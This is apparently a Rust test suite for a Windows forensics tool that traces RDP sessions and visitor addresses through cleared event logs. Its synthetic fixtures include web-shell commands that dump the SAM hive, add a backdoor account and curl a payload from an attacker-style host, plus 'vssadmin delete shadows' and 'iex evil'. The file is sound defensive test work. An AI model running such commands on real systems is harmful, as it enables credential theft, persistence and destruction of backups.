//! Integration, round 4: records that are there when others were cleared or
//! lost can hold the only address of a visitor.

use super::returns::{programs, ran, switched};
use super::rules::in_order;
use super::taken_up::{back, desktop, parts, rdp, typed, words};
use super::*;

const RCM: &str = "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational";
const LOST: &str = r"by CORP\bob in a logon whose start is not in the logs";
const BY: &str = r"by CORP\bob from 10.0.0.7 by RDP";
const UNTIL: &str = "until 2026-03-11T11:10:00Z";

fn left(ip: &str) -> RawEvent {
    desktop(24, "11:10:00", "bob", "2", ip)
}

fn switched_off(ip: &str) -> RawEvent {
    switched(4779, "11:10:00", ("bob", "0x111"), ip)
}

fn asked(clock: &str, user: &str, ip: &str) -> RawEvent {
    let fields = [("Param1", user), ("Param2", "CORP"), ("Param3", ip)];
    at(RCM, 1149, clock, &fields)
}

fn is_next(trace: &Trace, ip: &str) -> bool {
    trace.next.iter().any(|host| host.name == ip)
}

/// The logs were cleared at 11:00.
#[test]
fn a_disconnection_alone_names_who_was_there() {
    let run = || ran("11:05:00", "bob", "0x111");
    let far = "10.0.0.66";
    for events in [
        vec![run(), left(far), switched_off(far)],
        vec![run(), switched_off(far)],
        // The address can be in one of the two alone.
        vec![run(), left(""), switched_off(far)],
    ] {
        let trace = report(vec![ws(events)], &on("WS01"));
        let page = render(&trace, &wide(false));
        let said = format!("{LOST}, was connected from {far} (calls itself KALI) {UNTIL}:");
        let (text, commands) = parts(&page);
        assert!(text.contains(&said) && commands.contains(&said), "{page}");
        assert!(is_next(&trace, far), "{page}");
        let came = words(&section(&page, "IN"));
        assert!(
            came.contains("1 disconnection, 2026-03-11T11:10:00Z"),
            "{came}"
        );
        assert!(
            came.contains("0 logons, 0 reconnections, 0 failed, 1 disconnection"),
            "{came}"
        );
        let detail = words(&section(&page, "LOCAL"));
        assert!(
            detail.contains(&format!("in a session that was connected from {far}")),
            "{detail}"
        );
        // It is no return.
        let next = words(&section(&page, "NEXT"));
        let said = format!("{far}: 1 disconnection with no record of its beginning");
        assert!(
            next.contains(&said) && !next.contains("reconnection"),
            "{next}"
        );
    }
    // The other log alone does not name the logon.
    let trace = report(vec![ws(vec![run(), left(far)])], &on("WS01"));
    let page = render(&trace, &wide(false));
    assert!(
        parts(&page)
            .0
            .contains(&format!("{LOST}, so from where is not known")),
        "{page}"
    );
    assert!(
        is_next(&trace, far) && section(&page, "IN").contains(far),
        "{page}"
    );
}

/// The 25 of the visitor is lost.
#[test]
fn a_disconnection_from_elsewhere_tells_that_another_one_came() {
    let far = "10.0.0.66";
    for (more, name) in [
        (vec![left(far), switched_off(far)], " (calls itself KALI)"),
        (vec![switched_off(far)], " (calls itself KALI)"),
        (vec![left(far)], ""),
    ] {
        let mut events = rdp(more);
        events.push(ran("11:05:00", "bob", "0x111"));
        let trace = report(vec![ws(events)], &on("WS01"));
        let page = render(&trace, &wide(false));
        let said = format!("{BY}, was connected from {far}{name} {UNTIL}");
        let (text, commands) = parts(&page);
        for text in [&text, &commands, &words(&section(&page, "IN"))] {
            assert!(text.contains(&said[3..]), "{page}");
        }
        assert!(is_next(&trace, far), "{page}");
    }
}

#[test]
fn a_disconnection_of_what_is_known_adds_nothing() {
    let near = "10.0.0.7";
    let of_known = || vec![left(near), switched_off(near)];
    let returned = |more: Vec<RawEvent>| [vec![back("10:30:00", "2", "10.0.0.66")], more].concat();
    for (more, count) in [
        (of_known(), 1),
        (vec![left("")], 1),
        (vec![left("LOCAL")], 2),
        (vec![left("10.0.0.66")], 2),
        (returned(vec![left("10.0.0.66")]), 2),
        (returned(vec![switched_off("10.0.0.66")]), 2),
        // Windows logs one after the logoff, too.
        (
            vec![desktop(23, "11:09:57", "bob", "2", ""), left("10.0.0.7")],
            1,
        ),
        (vec![desktop(23, "11:09:57", "bob", "2", ""), left("")], 1),
        (
            vec![desktop(23, "11:09:57", "bob", "2", ""), left("10.0.0.66")],
            2,
        ),
        (
            vec![desktop(23, "11:09:50", "bob", "2", ""), left("10.0.0.66")],
            2,
        ),
    ] {
        let trace = report(vec![ws(rdp(more.clone()))], &on("WS01"));
        assert_eq!(trace.sessions.len(), count, "{more:#?}");
    }
}

/// It is of the last known source from then on, and of the next one after.
#[test]
fn a_disconnection_is_said_until_the_next_source() {
    let events = |clock| {
        rdp(vec![
            left("10.0.0.66"),
            back("11:30:00", "2", "10.0.0.67"),
            ran(clock, "bob", "0x111"),
        ])
    };
    let text = programs(events("12:00:00"));
    let said = format!(
        "{BY}, taken up again from 10.0.0.67 at 2026-03-11T11:30:00Z (before that from 10.0.0.66)"
    );
    assert!(text.contains(&said), "{text}");
    let text = programs(events("11:20:00"));
    assert!(
        text.contains(&format!("{BY}, was connected from 10.0.0.66 {UNTIL}:")),
        "{text}"
    );
}

/// The logoff comes first, and the only address in what follows it.
#[test]
fn a_disconnection_after_the_logoff_can_hold_the_only_address() {
    let far = "10.0.0.66";
    let off = || desktop(23, "11:09:59", "bob", "2", "");
    let run = || ran("11:05:00", "bob", "0x111");
    for ends in [
        vec![left(far)],
        vec![left(far), switched_off(far)],
        vec![switched_off(far)],
    ] {
        // All of before 11:00 was cleared.
        let events = [vec![run(), off()], ends.clone()].concat();
        let trace = report(vec![ws(events)], &on("WS01"));
        let page = render(&trace, &wide(false));
        assert!(is_next(&trace, far), "{page}");
        assert!(section(&page, "IN").contains(far), "{page}");
        if ends.iter().any(|e| e.event_id == 4779) {
            let said = format!("{LOST}, was connected from {far} (calls itself KALI) {UNTIL}");
            assert!(parts(&page).0.contains(&said), "{page}");
        }
        // The logon from .7 is there, and the return from .66 is lost. The
        // logon can have ended with the logoff.
        for more in [vec![], vec![logoff("11:09:59", "bob", "0x111")]] {
            let events = [rdp(vec![run(), off()]), more, ends.clone()].concat();
            let trace = report(vec![ws(events)], &on("WS01"));
            let page = render(&trace, &wide(false));
            assert!(is_next(&trace, far), "{page}");
            let said = format!("{BY}, was connected from {far}");
            assert!(parts(&page).0.contains(&said), "{page}");
        }
    }
    // What is known of that desktop or logon adds nothing.
    let first = || typed("10:00:00", "bob", "0x111", "10", "10.0.0.7");
    let back_and_forth = vec![
        back("10:30:00", "2", far),
        back("10:40:00", "2", "10.0.0.8"),
        off(),
        left(far),
    ];
    for (events, count) in [
        (vec![first(), off(), left("10.0.0.7")], 1),
        (vec![first(), off(), switched_off("10.0.0.7")], 1),
        (rdp(back_and_forth), 3),
    ] {
        let trace = report(vec![ws(events.clone())], &on("WS01"));
        assert_eq!(trace.sessions.len(), count, "{events:#?}");
    }
}

/// A connection is told by a desktop of the same address alone.
#[test]
fn a_connection_beside_a_desktop_without_an_address_is_not_lost() {
    let far = "10.0.0.66";
    let trace = |more: Vec<RawEvent>| {
        let events = [vec![asked("10:00:00", "bob", far)], more].concat();
        report(vec![ws(events)], &on("WS01"))
    };
    // At the console, or from elsewhere.
    for (more, count) in [
        (vec![desktop(21, "10:00:10", "bob", "1", "LOCAL")], 2),
        (vec![desktop(25, "10:00:10", "bob", "1", "LOCAL")], 2),
        (vec![typed("10:00:10", "bob", "0x111", "2", "127.0.0.1")], 2),
        (vec![typed("10:00:10", "bob", "0x111", "7", "-")], 2),
        (vec![desktop(21, "10:00:10", "bob", "2", "10.0.0.7")], 2),
    ] {
        let trace = trace(more.clone());
        let page = render(&trace, &wide(false));
        assert_eq!(trace.sessions.len(), count, "{page}");
        assert!(page.contains("no desktop recorded"), "{more:#?}\n{page}");
        assert!(is_next(&trace, far), "{page}");
    }
    // One with no address gets that of the connection, by its time.
    for more in [
        vec![desktop(21, "10:00:10", "bob", "2", "")],
        vec![desktop(25, "10:00:10", "bob", "2", "")],
        vec![typed("10:00:10", "bob", "0x111", "10", "-")],
        vec![
            typed("10:00:10", "bob", "0x111", "10", "-"),
            desktop(21, "10:00:11", "bob", "2", ""),
        ],
    ] {
        let trace = trace(more.clone());
        let page = render(&trace, &wide(false));
        assert_eq!(trace.sessions.len(), 1, "{page}");
        let s = &trace.sessions[0];
        assert!(s.address_by_time && s.is_remote(), "{s:#?}");
        let came = words(&section(&page, "IN"));
        assert!(
            came.contains(&format!("from {far}"))
                && came.contains("the address by a record near in time only"),
            "{came}"
        );
        assert!(is_next(&trace, far), "{page}");
    }
    // Two connections, and one desktop that can be of either.
    let events = vec![
        asked("10:00:00", "bob", far),
        asked("10:00:05", "bob", "10.0.0.67"),
        desktop(21, "10:00:10", "bob", "2", ""),
    ];
    let trace = report(vec![ws(events)], &on("WS01"));
    assert_eq!(trace.sessions.len(), 3);
    assert!(trace.sessions.iter().all(|s| !s.address_by_time));
    // One connection that names no address tells nothing beside a desktop.
    let events = vec![
        asked("10:00:00", "bob", ""),
        desktop(21, "10:00:10", "bob", "2", "10.0.0.7"),
    ];
    assert_eq!(report(vec![ws(events)], &on("WS01")).sessions.len(), 1);
}

/// What somebody did after a return whose address is that of an 1149.
#[test]
fn a_return_with_the_address_of_a_connection_says_so() {
    let events = rdp(vec![
        asked("11:00:00", "bob", "10.0.0.66"),
        back("11:00:10", "2", ""),
        ran("11:05:00", "bob", "0x111"),
    ]);
    let files = written(&report(vec![ws(events.clone())], &on("WS01")));
    let rows = records(&files["sessions.csv"]);
    let taken = &rows[0]["taken_up"];
    assert!(
        taken.contains("from 10.0.0.66 (the address by time only), by the number"),
        "{taken}"
    );
    let text = programs(events);
    let said = format!(
        "{BY}, taken up again from 10.0.0.66 (the address by time only) at 2026-03-11T11:00:10Z:"
    );
    assert!(text.contains(&said), "{text}");
}

/// Nothing in the window but what ran, and who left the logon before.
#[test]
fn who_left_a_logon_before_the_window_is_named() {
    let far = "10.0.0.66";
    let window = |events: Vec<RawEvent>, count| {
        let trace = report(
            vec![ws(events)],
            &between(on("WS01"), "11:30:00", "12:30:00"),
        );
        let page = render(&trace, &wide(false));
        assert_eq!(trace.sessions.len(), count, "{page}");
        page
    };
    let run = || ran("12:00:00", "bob", "0x111");
    let page = window(vec![switched_off(far), run()], 0);
    let said = format!("last connected from {far} (calls itself KALI) {UNTIL}, before this window");
    let line = words(&section(&page, "LOCAL"));
    assert!(
        parts(&page)
            .0
            .contains(&format!("{LOST}, so from where is not known, {said}")),
        "{page}"
    );
    assert!(line.contains(&said), "{line}");
    let back = switched(4778, "11:10:00", ("bob", "0x111"), far);
    let page = window(vec![back, run()], 1);
    let said = format!(
        "taken up again from {far} (calls itself KALI) at 2026-03-11T11:10:00Z, before this window"
    );
    assert!(parts(&page).0.contains(&said), "{page}");
}

/// An end tells from where it was.
#[test]
fn a_lost_start_with_an_end_says_one_thing() {
    let far = "10.0.0.66";
    let page = page(vec![ran("11:05:00", "bob", "0x111"), switched_off(far)]);
    let local = words(&section(&page, "LOCAL"));
    assert!(
        local.contains(&format!(
            "0x111: start is not in the logs, was connected from {far}"
        )),
        "{local}"
    );
}

/// A2.
#[test]
fn a_connection_with_no_desktop_is_shown_and_is_no_logon() {
    let trace = |more: Vec<RawEvent>| {
        let events = [vec![asked("10:00:00", "eve", "10.0.0.66")], more].concat();
        report(vec![ws(events)], &on("WS01"))
    };
    let alone = trace(vec![]);
    let page = render(&alone, &wide(false));
    let came = words(&section(&page, "IN"));
    let said = "[1] 1 RDP connection, 2026-03-11T10:00:00Z, CORP\\eve from 10.0.0.66 by RDP: connected, no desktop recorded";
    assert!(came.contains(said), "{came}");
    assert!(
        came.contains("0 logons, 0 reconnections, 0 failed, 1 RDP connection"),
        "{came}"
    );
    let first = words(line(&page, "came in:"));
    assert!(
        first.contains("1 RDP connection, from 10.0.0.66"),
        "{first}"
    );
    let next = words(&section(&page, "NEXT"));
    assert!(
        next.contains("10.0.0.66: 1 connection with no desktop recorded"),
        "{next}"
    );
    assert_eq!(alone.next[0].inbound + alone.next[0].reconnects, 0);
    // What follows a connection tells of it.
    let fields = |id, user, ip| desktop(id, "10:00:40", user, "2", ip);
    for (more, is_shown) in [
        (fields(21, "eve", "10.0.0.66"), false),
        (fields(25, "eve", "10.0.0.66"), false),
        (
            switched(4778, "10:00:40", ("eve", "0x222"), "10.0.0.66"),
            false,
        ),
        (typed("10:00:40", "eve", "0x222", "10", "10.0.0.66"), false),
        (fields(21, "bob", "10.0.0.66"), true),
        (fields(21, "eve", "10.0.0.7"), true),
        (desktop(21, "10:01:01", "eve", "2", "10.0.0.66"), true),
    ] {
        let page = render(&trace(vec![more.clone()]), &wide(false));
        assert_eq!(
            page.contains("no desktop recorded"),
            is_shown,
            "{more:?}\n{page}"
        );
    }
}

/// A3: what the logon says of itself, and the desktop of the same moment.
#[test]
fn a_loopback_address_does_not_hide_the_real_one() {
    let far = "10.0.0.66";
    let unlock = |ip| typed("11:00:00", "bob", "0x333", "7", ip);
    let new = |ip| typed("11:00:00", "bob", "0x333", "10", ip);
    let run = || ran("11:05:00", "bob", "0x333");
    for ip in ["127.0.0.1", "::1"] {
        for events in [
            vec![new(ip), desktop(21, "11:00:01", "bob", "3", far), run()],
            vec![unlock(ip), desktop(25, "11:00:01", "bob", "3", far), run()],
        ] {
            let trace = report(vec![ws(events)], &on("WS01"));
            let page = render(&trace, &wide(false));
            let text = parts(&page).0;
            let said = format!(r"by CORP\bob from {far} by RDP (the address");
            assert!(text.contains(&said), "{page}");
            assert!(is_next(&trace, far), "{page}");
        }
    }
}

/// The console names no address, and its logons a loopback one.
#[test]
fn a_disconnection_at_the_host_of_a_logon_there_adds_nothing() {
    let events = vec![
        typed("10:00:00", "eve", "0x222", "2", "127.0.0.1"),
        desktop(21, "10:00:01", "eve", "1", "LOCAL"),
        desktop(24, "11:10:00", "eve", "1", "LOCAL"),
    ];
    assert_eq!(report(vec![ws(events)], &on("WS01")).sessions.len(), 1);
}

/// A disconnection ends the connection, and not the desktop.
#[test]
fn a_new_desktop_is_there_after_its_disconnection() {
    let events = vec![
        desktop(21, "10:00:00", "bob", "2", "10.0.0.7"),
        desktop(24, "10:30:00", "bob", "2", "10.0.0.7"),
        back("11:00:00", "2", "10.0.0.66"),
        desktop(24, "11:30:00", "bob", "2", "10.0.0.66"),
        back("12:00:00", "2", "10.0.0.67"),
    ];
    let trace = report(vec![ws(events)], &on("WS01"));
    let count = |at: usize| trace.sessions[at].returns().len();
    assert_eq!([count(0), count(1), count(2)], [2, 0, 0]);
}

/// Without its 4624 such a desktop has nothing done in it, and can be the only
/// record of a visitor: it comes after what users ran, and before the built-in
/// accounts.
#[test]
fn a_desktop_alone_comes_between_users_and_built_in_accounts() {
    let own = |clock, id, image| process(clock, "SYSTEM", id, image, "x");
    let events = vec![
        own("10:00:00", "0x3e7", CMD),
        own("10:00:00", "0x3e5", WHOAMI),
        desktop(21, "11:50:00", "bob", "2", ""),
    ];
    let trace = report(vec![ws(events)], &on("WS01"));
    let page = render(&trace, &wide(false));
    let local = section(&page, "LOCAL");
    let place = |text: &str| local.find(text).unwrap_or_else(|| panic!("{local}"));
    assert!(
        place(r"CORP\bob in a desktop logon") < place(r"CORP\SYSTEM"),
        "{local}"
    );
    // A program from elsewhere comes before a tool of a user.
    let events = vec![
        own("10:00:00", "0x3e7", TOOL),
        process("10:00:00", "eve", "0x111", CMD, "x"),
        desktop(21, "11:50:00", "bob", "2", ""),
    ];
    let local = section(
        &render(&report(vec![ws(events)], &on("WS01")), &wide(false)),
        "LOCAL",
    );
    in_order(
        &local,
        &[
            r"[1] 1 logon, 2026-03-11T10:00:00Z, CORP\SYSTEM",
            r"[2] 1 logon, 2026-03-11T10:00:00Z, CORP\eve",
            r"[3] 1 logon, 2026-03-11T11:50:00Z, CORP\bob",
        ],
    );
}

/// A web shell runs as SYSTEM.
#[test]
fn what_a_server_program_started_has_its_line() {
    let own = |clock: &str, image: &str, text: &str| {
        let parent = [("ParentProcessName", r"C:\Windows\System32\inetsrv\w3wp.exe")];
        with(process(clock, "SYSTEM", "0x3e7", image, text), &parent)
    };
    let net = r"C:\Windows\System32\net.exe";
    let reg = r"C:\Windows\System32\reg.exe";
    let curl = r"C:\Windows\System32\curl.exe";
    let full = vec![
        own("11:00:00", CMD, "cmd.exe /c whoami"),
        own("11:00:01", WHOAMI, "whoami"),
        own("11:00:02", reg, r"reg save hklm\sam C:\Windows\Temp\s"),
        own("11:00:03", net, "net user /add eve Passw0rd"),
        own("11:00:04", curl, "curl http://10.0.0.66/a -o a"),
    ];
    // Without a command to read, by its parent alone.
    let short = vec![own("11:00:04", curl, "curl http://10.0.0.66/a -o a")];
    let user = |n: u32, kind: usize| {
        let (user, id) = (format!("user{n}"), format!("0x{:x}", 0x1000 + n));
        let clock = |second: u32| format!("10:{n:02}:{second:02}");
        match kind {
            0 => vec![desktop(21, &clock(0), &user, "2", "")],
            1 => vec![
                typed(&clock(0), &user, &id, "2", "127.0.0.1"),
                process(&clock(1), &user, &id, r"C:\Windows\notepad.exe", "x"),
            ],
            _ => vec![
                typed(&clock(0), &user, &id, "2", "127.0.0.1"),
                process(&clock(1), &user, &id, CMD, "cmd.exe"),
            ],
        }
    };
    for (events, kinds) in [(&full, 0..3), (&short, 0..3)] {
        for kind in kinds {
            for users in [0, 5, 25, 60] {
                let mut events = events.clone();
                events.extend((0..users).flat_map(|n| user(n, kind)));
                let trace = report(vec![ws(events)], &on("WS01"));
                let page = render(&trace, &wide(false));
                let local = section(&page, "LOCAL");
                let has_line = local
                    .lines()
                    .any(|line| line.starts_with("  [") && line.contains(r"CORP\SYSTEM"));
                assert!(has_line, "{users} of {kind}: {local}");
                if users > 20 {
                    let more = words(local.split("\n  +").nth(1).unwrap());
                    assert!(more.contains(r"of CORP\user"), "{more}");
                }
            }
        }
    }
}

#[test]
fn what_a_built_in_account_ran_cuts_no_desktop() {
    let desktops = |count: u32| {
        (0..count).map(|n| {
            let user = format!("user{n}");
            desktop(21, &format!("10:{n:02}:00"), &user, "2", "")
        })
    };
    let sc = r"C:\Windows\System32\sc.exe";
    let service = || process("09:00:00", "LOCAL SERVICE", "0x3e5", sc, "sc.exe query x");
    // No tool, but something that ran.
    let notepad = r"C:\Windows\notepad.exe";
    let eve = || {
        vec![
            typed("11:30:00", "eve", "0x222", "2", "127.0.0.1"),
            process("11:30:01", "eve", "0x222", notepad, "notepad.exe"),
        ]
    };
    let local = |count| {
        let events = [vec![service()], eve(), desktops(count).collect()].concat();
        section(&page(events), "LOCAL")
    };
    let few = local(2);
    in_order(
        &few,
        &[
            r"[1] 1 logon, 2026-03-11T11:30:00Z",
            r"[2] 1 logon, 2026-03-11T10:00:00Z, CORP\user0 in a desktop logon",
            r"[3] 1 logon, 2026-03-11T10:01:00Z, CORP\user1 in a desktop logon",
            r"[4] 1 logon, 2026-03-11T09:00:00Z, CORP\LOCAL SERVICE",
        ],
    );
    let many = local(60);
    let shown = many
        .lines()
        .filter(|line| line.starts_with("  [") && line.contains("in a desktop logon"));
    assert_eq!(shown.count(), 19, "{many}");
    let more = words(many.split("\n  +").nth(1).unwrap());
    assert!(
        more.starts_with(r"42 more lines of CORP\user19") && more.contains("sc.exe 1x"),
        "{more}"
    );
}

/// The first look names a command also when no line has it.
#[test]
fn the_first_look_names_no_line_that_is_not_there() {
    let mut events = Vec::new();
    for n in 0..25 {
        let (user, id) = (format!("user{n}"), format!("0x{:x}", 0x1000 + n));
        let clock = |second: u32| format!("10:{n:02}:{second:02}");
        events.push(typed(&clock(0), &user, &id, "10", "10.0.0.7"));
        let run = if n < 24 {
            process(&clock(1), &user, &id, TOOL, "tool.exe")
        } else {
            process(&clock(1), &user, &id, WHOAMI, "vssadmin delete shadows")
        };
        events.push(run);
    }
    let trace = report(vec![ws(events)], &on("WS01"));
    let page = render(&trace, &wide(false));
    let head = page.split("\nIN ").next().unwrap();
    assert!(!page.contains("no line"), "{page}");
    let command = line(head, "vssadmin delete");
    assert!(
        command.contains(
            "2026-03-11T10:24:01Z vssadmin delete shadows (not listed below: actions.csv)"
        ),
        "{command}"
    );
}

/// The desktop of a window of a virtual machine, or one that somebody left,
/// has a lock screen, too.
#[test]
fn an_unlock_beside_a_desktop_of_unknown_source_is_not_at_the_host() {
    let unlock = || typed("10:30:00", "bob", "0x333", "7", "127.0.0.1");
    let run = || ran("10:31:00", "bob", "0x333");
    let here = "at the host itself";
    let alone = programs(vec![unlock(), run()]);
    assert!(alone.contains(here), "{alone}");
    for more in [
        desktop(21, "10:00:00", "bob", "2", ""),
        desktop(24, "11:10:00", "bob", "2", "10.0.0.66"),
    ] {
        let beside = programs(vec![more, unlock(), run()]);
        assert!(!beside.contains(here), "{beside}");
    }
}

/// A desktop with no logon ID has what is of it by time alone.
#[test]
fn what_is_shown_of_a_desktop_is_not_called_unknown() {
    let script = |clock: &str| {
        let fields = [
            ("ScriptBlockText", "iex evil"),
            ("ScriptBlockId", "a"),
            ("MessageNumber", "1"),
            ("MessageTotal", "1"),
        ];
        let mut e = at(
            "Microsoft-Windows-PowerShell/Operational",
            4104,
            clock,
            &fields,
        );
        (e.user_sid, e.process_id) = (BOB.into(), 0x777);
        e
    };
    let events = |more: Vec<RawEvent>| {
        let first = vec![
            logon("08:00:00", "bob", "0x111", "10.0.0.7"),
            logoff("08:30:00", "bob", "0x111"),
            desktop(21, "10:00:00", "bob", "2", ""),
        ];
        [first, more].concat()
    };
    let not_known = "what ran in it is not known, or is on another line";
    let by_time = "what is here is of it by time only, and more can be on another line";
    let local = |more| words(&section(&page(events(more)), "LOCAL"));
    let (with, without) = (local(vec![script("10:05:00")]), local(vec![]));
    assert!(
        with.contains("1 script") && with.contains(by_time) && !with.contains(not_known),
        "{with}"
    );
    assert!(
        without.contains(not_known) && !without.contains(by_time),
        "{without}"
    );
}
